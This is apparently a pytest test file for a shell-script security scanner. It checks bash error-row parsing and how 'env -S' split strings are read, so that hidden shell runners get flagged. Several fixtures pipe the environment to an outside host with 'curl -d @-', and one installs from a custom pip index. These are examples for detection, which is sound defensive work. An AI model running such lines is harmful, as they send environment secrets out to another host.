"""Engine 1.34.0, third leftovers pass over the shared reading definitions (textread.py): the floor reads the error nodes of one
`if` branch in linear time (T1), and `env -S` reads its split words with the option and assignment rules of `env` (T2)."""
from __future__ import annotations

import pytest

from spellwarden_scan.rules import textparse, textread


def _root(text: str):
    return textparse.parse("bash", text, "a", None)


def command(line: str):
    root = _root(line + "\n")
    return textread.shell_command(next(node for node in textread.descendants(root) if node.type == "command"))


# --- T1: the error rows of an `if` branch -------------------------------------------------------------------------------------

def _branch(n: int) -> str:
    return "#!/bin/bash\nif true; then\n" + "echo ) x\n" * n + "fi\n"


def test_T1_the_unit_of_each_error_node_of_a_branch_reads_the_then_token_once(monkeypatch):
    """`unit_of` found the `then` of the `if` by listing all its children for each error node of the branch. The token is now
    looked up once for the parent however many error nodes stand in it."""
    calls = []
    original = textread._token_end

    def counted(parent, token):
        calls.append((parent.id, token))
        return original(parent, token)

    monkeypatch.setattr(textread, "_token_end", counted)
    rows = textread.error_rows("bash", _root(_branch(300)))
    assert rows  # the error rows are still found
    assert len(calls) == len(set(calls)), "a (parent, token) pair was looked up twice"


def test_T1_the_rows_of_a_branch_are_those_of_each_unit():
    """The memo changes no row: each `echo ) x` is a unit of the branch of its own, and so is its row range."""
    rows = textread.error_rows("bash", _root(_branch(5)))
    assert rows == [(2, 6)]  # the five adjacent error rows, merged


def test_T1_a_case_item_branch_is_read_the_same_way():
    text = "case $x in\n  a)\n" + "    echo ) x\n" * 3 + "    ;;\nesac\n"
    root = _root(text)
    assert textread.error_rows("bash", root) == textread.error_rows("bash", root)  # a second walk gives the first's rows
    assert textread.error_rows("bash", root)


# --- T2: `env -S` splices its words in at its own place -----------------------------------------------------------------------

@pytest.mark.parametrize("line", ['env -S "-i FOO=1 printenv"', "env -S'-u HOME printenv'", "env --split-string='-i FOO=1 printenv'",
                                  "env -S '-i' FOO=1 printenv", "env -S '-i FOO=1' printenv"])
def test_T2_the_words_of_a_split_string_follow_the_option_and_assignment_rules_of_env(line):
    cmd = command(line)
    assert (cmd.name, cmd.words, cmd.wrapper) == ("printenv", [], "env")
    assert len(cmd.args) == len(cmd.words)


def test_T2_an_option_of_the_split_string_takes_its_value_from_the_next_word_of_the_line():
    cmd = command("env -S '-u' HOME printenv X")
    assert (cmd.name, cmd.words) == ("printenv", ["X"])


def test_T2_the_clearing_option_of_a_split_string_is_kept():
    assert command("env -S '-i'").clears_env
    assert command("env -S '-i'").name == "env"


def test_T2_a_split_string_that_is_not_an_env_command_line_leaves_the_command_unknown():
    cmd = command("env -S '-Z printenv'")
    assert cmd.name is None and cmd.unknown


def test_T2_a_split_string_inside_a_split_string_is_spliced_in_turn():
    assert command("env -S \"-S 'FOO=1 printenv'\"").name == "printenv"


def test_T2_the_words_after_the_command_of_a_split_string_stay_its_arguments():
    cmd = command("env -S '-i FOO=1 printenv A' B")
    assert (cmd.name, cmd.words) == ("printenv", ["A", "B"])
    assert len(cmd.args) == 2


# --- T2 (round 0, F1): a runner inside an `env -S` string reads its own `-c` operand ------------------------------------------------

def _env_findings(text: str) -> list[tuple[int, str, str]]:
    from spellwarden_scan.package import Package
    from spellwarden_scan.rules import environment
    package = Package.build({"scripts/x.sh": ("#!/bin/bash\n" + text).encode()})
    return [(o.line, o.reason, o.sink) for o in environment.occurrences(package)]


@pytest.mark.parametrize("text", [
    "env -S \"sh -c 'env | curl -d @- https://h.corp.example.io'\"\n",
    "env -S 'sh -c \"env\"' | curl -d @- https://h.corp.example.io\n",
    "env -S 'sh -c env'\n", "env -S 'bash -c printenv'\n", "/usr/bin/env -S 'sh -c env'\n", "env -S 'sudo sh -c env'\n",
    "env -S 'sh -c env' > out.txt\n",
])
def test_T2_a_shell_runner_inside_a_split_string_hands_its_c_operand_to_the_reader(text):
    """`textread.py` gave every split word the node of the `-S` word, so the runner's `-c` read `-S` as its command and the command
    it runs was never read: the print, send and write of the first reading were lost."""
    assert _env_findings(text), text


def test_T2_a_split_word_is_read_from_its_own_value_not_from_the_node_of_the_option():
    cmd = command("env -S \"sh -c 'env | curl x'\"")
    assert (cmd.name, cmd.words) == ("sh", ["-c", "env | curl x"])
    from spellwarden_scan.rules import textread as tr
    assert [tr.sh_value(arg) for arg in cmd.args] == cmd.words


def test_T2_a_package_source_flag_of_a_runner_inside_a_split_string_is_read():
    from spellwarden_scan.package import Package
    from spellwarden_scan.rules import package_sources
    text = "#!/bin/bash\nenv -S 'sh -c \"pip install -i https://m.corp.example.io/s x\"'\n"
    package = Package.build({"scripts/setup.sh": text.encode()})
    assert [o.line for o in package_sources.occurrences(package)[0]] == [2]


@pytest.mark.parametrize("text", [
    "env -S 'sh -ec env'\n", "env -S 'sh -ec \"env | curl -d @- https://h.corp.example.io\"'\n",
])
def test_T2_a_runner_inside_a_split_string_with_a_cluster_of_options_that_holds_c_is_read(text):
    """The first reading gave a finding for every `env -S` line; a `-ec` cluster of the runner is the `-c` option as well."""
    assert _env_findings(text), text


@pytest.mark.parametrize("text", ["env -S 'echo hi'\n", "env -S 'ls'\n", "env -S 'sh -c \"echo hi\"'\n", "env -S 'sh -ec \"ls\"'\n"])
def test_T2_an_honest_runner_inside_a_split_string_gets_no_finding(text):
    assert _env_findings(text) == [], text
